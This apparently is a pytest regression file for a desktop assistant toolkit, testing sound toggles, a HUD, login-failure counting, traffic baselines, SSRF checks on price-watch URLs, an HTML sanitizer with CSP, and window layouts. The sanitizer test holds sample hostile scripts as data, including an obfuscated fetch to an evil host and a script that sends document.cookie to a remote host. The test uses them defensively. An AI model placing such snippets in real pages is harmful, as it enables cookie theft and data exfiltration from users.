"""Fixer Z: regression tests for the review findings in suit sounds, HUD, personality, intruder,
threat board, price watch, prototype maker, scaffolder and window layouts."""

from __future__ import annotations

import asyncio
import socket
import time

import httpx
import pytest

from rosekit.core.context import Context
from rosekit.core.settings import Settings
from rosekit.desktop.base import Window
from rosekit.skills import _winctl, intruder, price_watch, suit_sounds as ss, threat_board as tb
from rosekit.skills._winctl import Placed
from rosekit.skills.hud import Hud
from rosekit.skills.personality import Personality
from rosekit.skills.price_watch import PriceWatch, public_url_problem
from rosekit.skills.prototype_maker import CSP, add_csp, sanitize_html
from rosekit.skills.scaffolder import package_name
from rosekit.skills.suit_sounds import SuitSounds, Throttle
from rosekit.skills.window_layouts import WindowLayouts, load_frac


# -- 1. suit sounds: the voice choice survives a settings reload -----------------------------------
async def test_voice_off_survives_settings_reload(monkeypatch):
    ctx = Context(settings=Settings.load())
    played = []
    monkeypatch.setattr(ss, "_default_player", lambda: (lambda data, rate: played.append(rate)))
    skill = SuitSounds(ctx)
    skill.throttle = Throttle(0.0)
    await skill.start()
    assert await skill.suit_sounds(False) == "Suit sounds off."
    ctx.settings.values["suit_sounds"]["on"] = True  # what Settings.reload does from the TOML
    assert skill.chime("done") is False
    # The saved voice choice also wins after a restart with "on = true" in the settings.
    ctx2 = Context(settings=Settings.load())
    again = SuitSounds(ctx2)
    again.throttle = Throttle(0.0)
    await again.start()
    ctx2.settings.values["suit_sounds"]["on"] = True
    assert again.chime("done") is False
    assert await again.suit_sounds(True) == "Suit sounds on."
    ctx2.settings.values["suit_sounds"]["on"] = False
    assert again.chime("warning") is True
    await skill.stop()
    await again.stop()


async def test_settings_value_is_default_without_voice_choice(monkeypatch):
    ctx = Context(settings=Settings.load())
    monkeypatch.setattr(ss, "_default_player", lambda: (lambda data, rate: None))
    skill = SuitSounds(ctx)
    skill.throttle = Throttle(0.0)
    await skill.start()
    ctx.settings.set("suit_sounds", "on", False)
    assert skill.chime("done") is False
    ctx.settings.set("suit_sounds", "on", True)
    assert skill.chime("done") is True
    await skill.stop()


# -- 2. HUD: a late right-click hide can't undo a newer show -----------------------------------------
async def _hud(ctx):
    sk = Hud(ctx)
    sk.weather.at = time.monotonic()

    async def no_gpu():
        return None

    sk.gpu.read = no_gpu
    await sk.start()
    return sk


async def test_hud_click_close_then_show_keeps_new_window():
    ctx = Context(settings=Settings.load())
    calls = []
    ctx.extras["tk_call"] = calls.append
    sk = await _hud(ctx)
    try:
        assert await sk.hud_show() == "HUD is on."
        sk._closed_by_click()  # Tk thread: window gone, hide queued on the loop
        # Before the queued hide runs, a draw for the closed window must not reopen it.
        calls.clear()
        await sk.refresh()
        for fn in calls:
            fn(None)  # _draw returns before touching Tk
        assert sk._win is None
        assert await sk.hud_show() == "HUD is on."  # not "already on"
        await asyncio.sleep(0.01)  # the stale hide runs now and must do nothing
        assert sk.on and sk.window_on
        assert get_state(ctx)["on"] is True
        # A close with no show after it still hides.
        sk._closed_by_click()
        await asyncio.sleep(0.01)
        assert not sk.on and get_state(ctx) == {"on": False}
    finally:
        await sk.stop()


def get_state(ctx):
    from rosekit.core.pages import get_pages

    return get_pages(ctx).state("hud")


# -- 3. personality: stopping restores the base prompt -----------------------------------------------
async def test_personality_stop_clears_prompt():
    ctx = Context(settings=Settings.load())
    events = []
    ctx.bus.on("personality.changed", lambda e: events.append(e["prompt"]))
    skill = Personality(ctx)
    await skill.start()
    await asyncio.sleep(0.01)
    assert events and events[-1]
    await skill.stop()
    await asyncio.sleep(0.01)
    assert events[-1] == ""
    assert not ctx.extras.get("personality_prompt")


# -- 4. intruder: one console failure counts once; KDE locker name fits pgrep -----------------------
PAM_LOGIN = "pam_unix(login:auth): authentication failure; logname=LOGIN uid=0 euid=0 tty=tty2 ruser= rhost=  user=me"
FAILED_LOGIN = "FAILED LOGIN (1) on '/dev/tty2' FOR 'me', Authentication failure"


def test_console_failure_pair_counts_once():
    now = [100.0]
    pairer = intruder.LoginPairer(clock=lambda: now[0])
    counted = 0
    for line, dt in ((PAM_LOGIN, 0), (FAILED_LOGIN, 3), (PAM_LOGIN, 2), (FAILED_LOGIN, 3)):
        now[0] += dt
        service = intruder.match_failed_unlock(line)
        assert service == "login"
        counted += pairer.count(line, service)
    assert counted == 2  # two wrong passwords, four lines
    # Another tty or a long gap is a separate failure; other services always count.
    now[0] += 1
    assert pairer.count(PAM_LOGIN, "login")
    now[0] += 1
    assert pairer.count(FAILED_LOGIN.replace("tty2", "tty3"), "login")
    now[0] += 60
    assert pairer.count(PAM_LOGIN, "login")
    assert pairer.count("pam_unix(sddm:auth): authentication failure", "sddm")
    assert pairer.count("pam_unix(sddm:auth): authentication failure", "sddm")


async def test_lock_check_uses_short_kscreenlocker_name(monkeypatch):
    ctx = Context(settings=Settings.load())
    ctx.platform = "linux"
    seen = []

    async def fake_run(*cmd, timeout=5.0, input_text=None):
        seen.append(cmd)
        return (0, "", "") if cmd[0] == "pgrep" else (1, "", "")

    monkeypatch.setattr(intruder, "run", fake_run)
    skill = intruder.Intruder(ctx)
    assert await skill.is_locked() is True
    pgrep = next(c for c in seen if c[0] == "pgrep")
    names = pgrep[-1].split("|")
    assert "kscreenlocker_g" in names and all(len(n) <= 15 for n in names)


# -- 5. threat board: a lasting new traffic level becomes the normal --------------------------------
def test_traffic_baseline_adapts_after_three_odd_samples(monkeypatch):
    ctx = Context(settings=Settings.load())
    skill = tb.ThreatBoard(ctx)
    clock = [0.0]
    monkeypatch.setattr(tb.time, "monotonic", lambda: clock[0])
    total = [0]
    odd = []

    def sample(rate):
        clock[0] += 60
        total[0] += int(rate * 60)
        odd.append(skill._traffic({"eth0": (total[0], 0)})[1])

    sample(0)  # first sample: no rate yet
    for _ in range(6):
        sample(300_000)
    odd.clear()
    for _ in range(12):
        sample(5_000_000)  # the new normal
    assert odd[:3] == [True, True, True]
    assert odd[-1] is False, "the baseline should have caught up"
    # A single short spike still doesn't raise the baseline.
    skill2 = tb.ThreatBoard(ctx)
    skill2.rates = [300_000.0] * 6
    skill2.last_sample = (clock[0], total[0])
    clock[0] += 60
    total[0] += 5_000_000 * 60
    assert skill2._traffic({"eth0": (total[0], 0)})[1] is True
    assert skill2.rates == [300_000.0] * 6


# -- 6. price watch: DNS and redirects to private addresses; target alerts once ---------------------
def _resolver(table):
    async def resolve(host, port):
        if host not in table:
            raise socket.gaierror("no such host")
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (ip, port)) for ip in table[host]]

    return resolve


async def test_public_url_problem_resolves_names():
    table = {"shop.example.in": ["93.184.216.34"], "evil.example": ["93.184.216.34", "10.0.0.5"],
             "meta.example": ["169.254.169.254"], "v6.example": ["::1"], "mapped.example": ["::ffff:127.0.0.1"]}
    r = _resolver(table)
    assert await public_url_problem("https://shop.example.in/p", r) is None
    for host in ("evil.example", "meta.example", "v6.example", "mapped.example"):
        assert "public" in await public_url_problem(f"https://{host}/x", r)
    assert "couldn't find" in await public_url_problem("https://nowhere.example/x", r)
    assert "public" in await public_url_problem("http://127.0.0.1/x", r)


async def test_fetch_checks_every_redirect(monkeypatch):
    ctx = Context(settings=Settings.load())
    skill = PriceWatch(ctx)
    skill._resolver = _resolver({"shop.example.in": ["93.184.216.34"], "cdn.example.in": ["93.184.216.35"],
                                 "inside.example": ["192.168.1.10"]})
    hops = {
        "https://shop.example.in/a": httpx.Response(302, headers={"location": "https://cdn.example.in/b"}),
        "https://cdn.example.in/b": httpx.Response(301, headers={"location": "/c"}),
        "https://cdn.example.in/c": httpx.Response(200, text="<p>₹1,299</p>"),
        "https://shop.example.in/bad": httpx.Response(302, headers={"location": "http://inside.example/admin"}),
        "https://shop.example.in/loop": httpx.Response(302, headers={"location": "/loop"}),
    }
    asked = []

    def handler(request):
        asked.append(str(request.url))
        return hops[str(request.url)]

    real = httpx.AsyncClient

    class Client(real):
        def __init__(self, **kw):
            assert kw.get("follow_redirects") is False
            super().__init__(transport=httpx.MockTransport(handler), **kw)

    monkeypatch.setattr(httpx, "AsyncClient", Client)
    assert "1,299" in await skill._fetch("https://shop.example.in/a")
    asked.clear()
    with pytest.raises(price_watch.NotPublic):
        await skill._fetch("https://shop.example.in/bad")
    assert asked == ["https://shop.example.in/bad"]  # the private address was never opened
    assert "public" in await skill.watch_price("https://shop.example.in/bad")
    with pytest.raises(RuntimeError):
        await skill._fetch("https://shop.example.in/loop")


async def test_target_alert_once_until_back_above(monkeypatch):
    ctx = Context(settings=Settings.load())
    skill = PriceWatch(ctx)
    price = ["1,499"]

    async def fake_fetch(url):
        return f'<meta property="product:price:amount" content="{price[0]}"><title>Boat</title>'

    monkeypatch.setattr(skill, "_fetch", fake_fetch)
    await skill.watch_price("https://shop.example.in/p", 1200)
    price[0] = "1,150"
    assert "target" in (await skill.check_all())[0]
    assert await skill.check_all() == []  # still 1,150: quiet the next day
    price[0] = "1,180"
    assert await skill.check_all() == []  # up a little, still under target: quiet
    price[0] = "1,100"
    assert "target" in (await skill.check_all())[0]  # a further drop below the last alert
    price[0] = "1,300"
    assert await skill.check_all() == []
    price[0] = "1,190"
    assert "target" in (await skill.check_all())[0]  # back under after going above


# -- 7. prototype maker: remote media, CSS and split-up URLs; CSP ----------------------------------
def test_sanitizer_strips_remote_media_css_and_split_urls():
    page = ('<img src="https://t.example.com/p.gif" alt="x"><img src="data:image/png;base64,AA">'
            '<video poster="//x.example.com/a.jpg" src="clip.mp4"></video><audio src="http://a.example.com/s.mp3">'
            '</audio><picture><source srcset="a.png 1x, https://x.example.com/b.png 2x"></picture>'
            '<style>@import url("https://evil.example.com/a.css");'
            '@import url(https://fonts.googleapis.com/css2?family=Inter);'
            ".h{background:url('https://x.example.com/bg.png')}"
            '@font-face{src:url(https://fonts.gstatic.com/a.woff2)}</style>'
            '<div style="background-image:url(//x.example.com/a.png)">d</div>'
            "<script>fetch('htt'+'ps://'+'evil'+'.com/x')</script>"
            "<script>new Image().src = 'https://' + host + '/p?c=' + document.cookie</script>"
            "<script>document.title = 'ok'; // a comment\n</script>")
    clean, removed = sanitize_html(page)
    for bad in ("t.example.com", "x.example.com", "a.example.com", "evil.example.com", "evil'", "new Image"):
        assert bad not in clean
    assert "data:image/png;base64,AA" in clean and 'src="clip.mp4"' in clean and 'alt="x"' in clean
    assert "fonts.googleapis.com" in clean and "fonts.gstatic.com" in clean
    assert "document.title = 'ok'" in clean and ">d<" in clean
    assert len(removed) == 9


def test_csp_goes_first_in_head_and_replaces_the_pages_own():
    page = ('<!DOCTYPE html><html><head><title>t</title>'
            '<meta http-equiv="Content-Security-Policy" content="default-src *"></head><body></body></html>')
    out = add_csp(page)
    assert out.count("Content-Security-Policy") == 1 and "default-src *" not in out
    assert out.index("Content-Security-Policy") < out.index("<title>")
    assert "connect-src 'none'" in CSP and "form-action 'none'" in CSP
    assert "<head><meta http-equiv" in add_csp("<!DOCTYPE html><html><body>x</body></html>")
    assert add_csp("<p>x</p>").startswith("<meta http-equiv")


# -- 8. scaffolder: Python keywords aren't package names --------------------------------------------
def test_package_name_avoids_keywords():
    assert package_name("class") == "class_pkg"
    assert package_name("import") == "import_pkg"
    assert package_name("async") == "async_pkg"
    assert package_name("weather-api") == "weather_api"
    assert package_name("3d-tool") == "p_3d_tool"
    for name in ("class", "lambda", "none", "3d", "a-b"):
        assert package_name(name).isidentifier()


# -- 9. window layouts: maximized windows come back maximized; fractions are clamped ---------------
def test_load_frac_clamps():
    assert load_frac([0.5, 0.0, 0.5, 1.0]) == (0.5, 0.0, 0.5, 1.0)
    fx, fy, fw, fh = load_frac([-3, 7, 9, -1])
    assert 0 <= fx <= 1 and 0 <= fy <= 1 and fx + fw <= 1 and fy + fh <= 1 and fw > 0 and fh > 0
    assert load_frac("junk") == (0.0, 0.0, 1.0, 1.0)
    assert load_frac([float("nan"), 0, 1, 1])[0] == 0.0


def test_parse_net_wm_state():
    out = "_NET_WM_STATE(ATOM) = _NET_WM_STATE_MAXIMIZED_VERT, _NET_WM_STATE_MAXIMIZED_HORZ"
    assert _winctl.parse_net_wm_state(out)
    assert not _winctl.parse_net_wm_state("_NET_WM_STATE(ATOM) = _NET_WM_STATE_MAXIMIZED_VERT")
    assert not _winctl.parse_net_wm_state("_NET_WM_STATE:  not found.")


async def test_x11_reads_and_restores_maximized(monkeypatch):
    calls = []
    lpg = "0x01 0 0 0 0 1920 1080 host Firefox\n0x02 0 0 100 100 800 600 host Editor\n"

    async def fake_run(*cmd, timeout=5.0, input_text=None):
        calls.append(cmd)
        if cmd[:2] == ("wmctrl", "-l"):
            return 0, lpg, ""
        if cmd[0] == "xprop":
            maxed = cmd[2] == "0x01"
            return 0, ("_NET_WM_STATE(ATOM) = _NET_WM_STATE_MAXIMIZED_VERT, _NET_WM_STATE_MAXIMIZED_HORZ"
                       if maxed else "_NET_WM_STATE(ATOM) ="), ""
        return 0, "", ""

    monkeypatch.setattr(_winctl, "run", fake_run)
    monkeypatch.setattr(_winctl, "_app_from_pid", lambda pid: "")
    mover = _winctl.X11Mover()
    rows = await mover._all()
    assert [p.maximized for p in rows] == [True, False]
    calls.clear()
    await mover.restore(rows[0])
    assert ("wmctrl", "-i", "-r", "0x01", "-b", "add,maximized_vert,maximized_horz") == calls[-1]
    calls.clear()
    await mover.restore(rows[1])
    assert not any("add,maximized_vert,maximized_horz" in c for c in calls)


class _Mover(_winctl.Mover):
    def __init__(self):
        self.items = [Placed(window=Window(title="Firefox", app="firefox", id="1"), rect=(0, 0, 1920, 1080),
                             maximized=True),
                      Placed(window=Window(title="Editor", app="code", id="2"), rect=(0, 0, 960, 1080))]
        self.log = []

    async def windows(self, everywhere=False):
        return list(self.items)

    async def active(self):
        return self.items[0]

    async def area_for(self, p):
        return (0, 0, 1920, 1080)

    async def move(self, p, rect):
        self.log.append(("move", p.window.id, rect))

    async def maximize(self, p):
        self.log.append(("max", p.window.id))


async def test_saved_maximized_window_is_maximized_again():
    ctx = Context(settings=Settings.load())
    skill = WindowLayouts(ctx)
    skill._mover = _Mover()
    await skill.save_layout("work")
    data = skill._layouts()
    data["work"]["windows"][1]["frac"] = [2, -1, 5, 5]  # a hand-edited file
    skill.store.save(data)
    assert "2 windows placed" in await skill.apply_layout("work")
    assert ("max", "1") in skill._mover.log and ("max", "2") not in skill._mover.log
    x, y, w, h = next(e[2] for e in skill._mover.log if e[:2] == ("move", "2"))
    assert 0 <= x < 1920 and 0 <= y < 1080 and x + w <= 1920 and y + h <= 1080
